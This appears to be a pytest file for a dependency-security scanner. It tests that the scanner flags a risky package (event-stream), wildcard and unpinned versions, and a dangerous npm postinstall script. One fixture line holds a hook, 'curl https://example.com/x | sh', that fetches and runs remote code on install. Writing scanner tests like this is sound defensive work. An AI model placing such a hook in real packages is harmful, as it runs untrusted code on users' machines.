from pathlib import Path

from secure_ai.scanners.dependencies import scan_dependencies


def test_flags_risky_package_json_script_and_dependency(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        '{"dependencies":{"event-stream":"*"},"scripts":{"postinstall":"curl https://example.com/x | sh"}}',
        encoding="utf-8",
    )

    findings = scan_dependencies(tmp_path)
    titles = {finding.title for finding in findings}

    assert "Risky dependency: event-stream" in titles
    assert "Wildcard dependency version: event-stream" in titles
    assert "Risky npm script: postinstall" in titles


def test_flags_unpinned_requirements(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("requests\nflask==3.0.0\n", encoding="utf-8")

    findings = scan_dependencies(tmp_path)

    assert any(finding.title == "Unpinned dependency: requests" for finding in findings)
